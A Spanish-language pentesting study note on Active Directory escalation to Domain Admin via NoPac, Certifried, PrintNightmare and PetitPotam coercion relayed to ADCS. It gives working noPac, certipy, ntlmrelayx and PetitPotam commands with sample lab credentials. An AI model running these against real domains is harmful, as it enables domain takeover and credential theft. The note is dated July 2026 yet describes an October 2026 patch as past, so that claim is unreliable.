---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Explotacion
Descripción: Las vulnerabilidades AD que llevan de un usuario cualquiera a Domain Admin (NoPac, Certifried, PetitPotam) y el patrón durable coacción→relay→ADCS
Fecha de actualización: 2026-07-21
Nota previa: "[[46 - El problema Double Hop de Kerberos]]"
Nota siguiente: "[[48 - Configuraciones erróneas varias]]"
Area: "[[AD Escalada y movimiento.base|Escalada y movimiento]]"
---
---

Cada cierto tiempo aparece una vulnerabilidad específica de AD que <mark style="background: #FFB86CA6;">lleva de un usuario cualquiera a Domain Admin en minutos</mark>. HTB cubre tres clásicas de 2021; la clave en 2026 es saber <mark style="background: #FFB8EBA6;">cuáles siguen vivas y cuál es el patrón que perdura</mark>.

# NoPac (CVE-2021-42278 + CVE-2021-42287)

*SamAccountName spoofing*: renombras una cuenta de equipo que controlas para suplantar al DC y obtienes un TGS como `SYSTEM` del DC → shell o DCSync directo.

```shell-session
$ noPac.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host DC01 --impersonate administrator -dump
```

Parcheada en noviembre de 2021, pero letal donde no se aplicó.

# Certifried (CVE-2022-26923)

La fusión de sAMAccountName spoofing con ADCS: <mark style="background: #FF5582A6;">un usuario estándar puede crear una cuenta de máquina</mark> (cuota por defecto `ms-DS-MachineAccountQuota=10`), falsificarle el `dNSHostName` para suplantar a un DC, y pedir un certificado de autenticación de máquina cuyo mapeo se resuelve por ese `dNSHostName` falso → certificado utilizable **como el DC** → TGT → DCSync.

```shell-session
$ certipy account update -u user@domain.local -p pass -user 'EVILPC$' -dns-hostname dc01.domain.local
$ certipy req -u 'EVILPC$' -p pass -ca <CA> -template Machine
```

Parcheada en mayo de 2022 (CVSS 8.8), pero sigue viva donde no se aplicó — hoy más habitual que noPac.

# PrintNightmare (CVE-2021-34527, hermana de CVE-2021-1675)

RCE/LPE en el servicio `Print Spooler`. <mark style="background: #FFB8EBA6;">El spooler sigue activo por defecto en muchos servidores</mark> (incluidos DCs mal endurecidos), así que compruébalo aunque el CVE sea viejo.

# PetitPotam y el patrón que perdura

`PetitPotam` (MS-EFSRPC) **coacciona** al DC para que se autentique contra ti. Por sí solo no es nada; combinado, es demoledor:

<mark style="background: #FF5582A6;">coacción → NTLM relay → ADCS</mark>. Fuerzas al DC a autenticarse ([[20 - Coerción de autenticación]]), retransmites esa autenticación ([[21 - NTLM Relay]]) al servicio de inscripción web de `ADCS` (ESC8) y obtienes un **certificado del DC**, que canjeas por un TGT y usas para DCSync.

```shell-session
$ impacket-ntlmrelayx -t http://ca01/certsrv/certfnsh.asp -smb2support --adcs
$ python3 PetitPotam.py <attacker-ip> <dc-ip>
```

> [!info]+ El vector durable de 2026: coerción + relay + ADCS
> **NoPac** y **PrintNightmare** están parcheados por defecto (parche de código) en sistemas actualizados. **PetitPotam no**: el parche de 2021 (`CVE-2021-36942`) solo cerró la invocación **no autenticada**; con cualquier credencial de dominio válida sigue coaccionando hoy — su mitigación real es de **configuración** (EPA en ADCS, SMB signing, restringir NTLM), no un parche que lo neutralice. Y eso es justo lo que no envejece: el patrón **coacción→relay→ADCS**. `Coercer` unifica los métodos de coacción (PetitPotam, PrinterBug, DFSCoerce…) y `Certipy` explota toda la familia de misconfiguraciones ADCS. Un ADCS mal configurado es hoy la vía más limpia a Domain Admin; el catálogo `ESC1`-`ESC16` y su explotación están en el sub-tema [[37 - Primer de ADCS|ADCS]] (en concreto el relay a la web de la CA, [[40 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)|ESC8]]), y el uso del certificado en [[15 - Pass the Certificate]].
>
> **Novedad de 2026** que amplía el patrón: `CVE-2026-70229` (parcheado oct-2026, CVSS 8.1) rompió la creencia de que «con LDAP signing el relay a LDAP muere». Mediante una reautenticación dentro de una sesión LDAP firmada con la clave del atacante, el relay NTLM a LDAP **funcionaba sobre 389/TCP aun con signing y channel binding exigidos** (escribiendo `msDS-AllowedToActOnBehalfOfOtherIdentity` → [[35 - Delegación basada en recursos (RBCD)|RBCD]]). Ya no basta exigir uno de los dos: hace falta signing + CBT **y** el parche de octubre de 2026. Esto reabre el relay directo a LDAP como alternativa a la ruta ADCS. Detalle en [[17 - Detección y evasión de la enumeración LDAP]].

> [!warning]+ Comprueba siempre el parche
> Antes de lanzar un exploit *bleeding-edge*, confirma el nivel de parche del objetivo: en un dominio al día son ruido inútil que dispara alertas. Su sitio es el entorno desactualizado —que abundan—. Telemetría en [[64 - Detección y evasión en AD]].
